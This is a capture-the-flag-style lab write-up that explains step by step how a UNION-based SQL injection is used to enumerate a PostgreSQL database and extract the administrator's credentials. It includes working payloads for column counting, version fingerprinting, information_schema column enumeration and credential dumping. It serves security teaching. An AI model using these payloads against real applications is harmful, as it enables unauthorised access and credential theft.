# SQL Injection Attack: Listing the Database Contents on Non-Oracle Databases

## Lab Overview

This lab contains a SQL Injection vulnerability in the product category filter.

The objective is to retrieve the administrator credentials by enumerating the database contents. Unlike previous labs where we only identified the database version, this lab requires us to discover:

1. The number of columns returned by the query.
2. The database type.
3. The table containing user information.
4. The column names containing usernames and passwords.
5. The administrator credentials.

---

## What is SQL Injection?

SQL Injection occurs when user input is inserted directly into a SQL query without proper validation.

For example:

```sql
SELECT product_name
FROM products
WHERE category='Gifts'
```

If the application fails to sanitize user input, an attacker can inject additional SQL statements and retrieve sensitive information from the database.

---

## Step 1: Determining the Number of Columns

Before performing a UNION attack, we must determine how many columns are returned by the original query.

The following payload was used:

```sql
' ORDER BY 2--
```

### Why ORDER BY?

The `ORDER BY` clause allows us to reference columns by number.

Example:

```sql
ORDER BY 1
ORDER BY 2
ORDER BY 3
```

If the query succeeds, that column number exists.

If the query fails, we have exceeded the number of columns available.

Since `ORDER BY 2--` worked successfully, we know that the query contains at least two columns.

---

## Step 2: Identifying the Database Type

The next objective is determining which database management system is being used.

The following payload was used:

```sql
' UNION SELECT version(),NULL--
```

The response displayed PostgreSQL version information.

### Why version()?

Many database systems expose version information through built-in functions.

For PostgreSQL:

```sql
version()
```

returns details such as:

```text
PostgreSQL 14.x ...
```

This confirms that the backend database is PostgreSQL.

---

## Step 3: Discovering Database Tables

Now that UNION injection is confirmed, we can enumerate tables stored within the database.

Non-Oracle databases expose metadata through a special schema called:

```sql
information_schema
```

This schema contains information about:

* Tables
* Columns
* Views
* Constraints

To retrieve table names, we can query metadata tables.

Eventually, the following table was identified:

```text
users_gwnvnh
```

### Why Is This Important?

The table name strongly suggests that it stores user account information.

This makes it a valuable target for further enumeration.

---

## Step 4: Discovering Column Names

Knowing the table name alone is not enough.

We must identify the columns contained within the table.

The following payload was used:

```sql
' UNION SELECT column_name,NULL
FROM information_schema.columns
WHERE table_name='users_gwnvnh'--
```

### Understanding the Query

```sql
information_schema.columns
```

contains metadata about every column in every table.

The condition:

```sql
WHERE table_name='users_gwnvnh'
```

restricts the results to columns belonging only to the user table.

This revealed the following columns:

```text
username_iuhosf
password_scrjce
```

### Why Query Metadata?

Without metadata enumeration, we would have to guess column names.

The Information Schema allows us to discover them directly.

---

## Step 5: Extracting User Credentials

Now we know:

### Table

```text
users_gwnvnh
```

### Username Column

```text
username_iuhosf
```

### Password Column

```text
password_scrjce
```

We can now retrieve the contents of these columns.

Payload:

```sql
' UNION SELECT username_iuhosf,password_scrjce
FROM users_gwnvnh--
```

### Understanding the Query

The query retrieves:

* Usernames from `username_iuhosf`
* Passwords from `password_scrjce`

from the table:

```sql
users_gwnvnh
```

Because the original query returns two columns, our UNION query also returns two columns.

The results are displayed directly within the application's response.

---

## Retrieving the Administrator Credentials

The UNION query revealed the usernames and passwords stored within the table.

Among the results was the administrator account.

Using the extracted credentials, we successfully logged in and solved the lab.

---

## Attack Flow Summary

The complete attack process was:

### Determine Column Count

```sql
' ORDER BY 2--
```

### Identify Database Type

```sql
' UNION SELECT version(),NULL--
```

### Identify Table Names

Enumerate tables using Information Schema.

Discovered:

```text
users_gwnvnh
```

### Identify Column Names

```sql
' UNION SELECT column_name,NULL
FROM information_schema.columns
WHERE table_name='users_gwnvnh'--
```

Discovered:

```text
username_iuhosf
password_scrjce
```

### Extract Credentials

```sql
' UNION SELECT username_iuhosf,password_scrjce
FROM users_gwnvnh--
```

### Login as Administrator

Use the extracted administrator credentials to authenticate successfully.

---

## Lab Result

The administrator credentials were extracted from the database and used to log in successfully.

![Lab Solved](images/1.jpg)

---

## Key Takeaways

* UNION attacks can be used to retrieve arbitrary database contents.
* `ORDER BY` helps determine the number of columns returned by a query.
* `version()` can reveal the backend database type.
* `information_schema` contains metadata about tables and columns.
* Enumerating metadata is often easier than guessing table or column names.
* Once table and column names are known, sensitive data can be extracted directly.
* Matching the correct number of columns is essential for successful UNION attacks.

The lab is solved once the administrator credentials are extracted and used to log in.

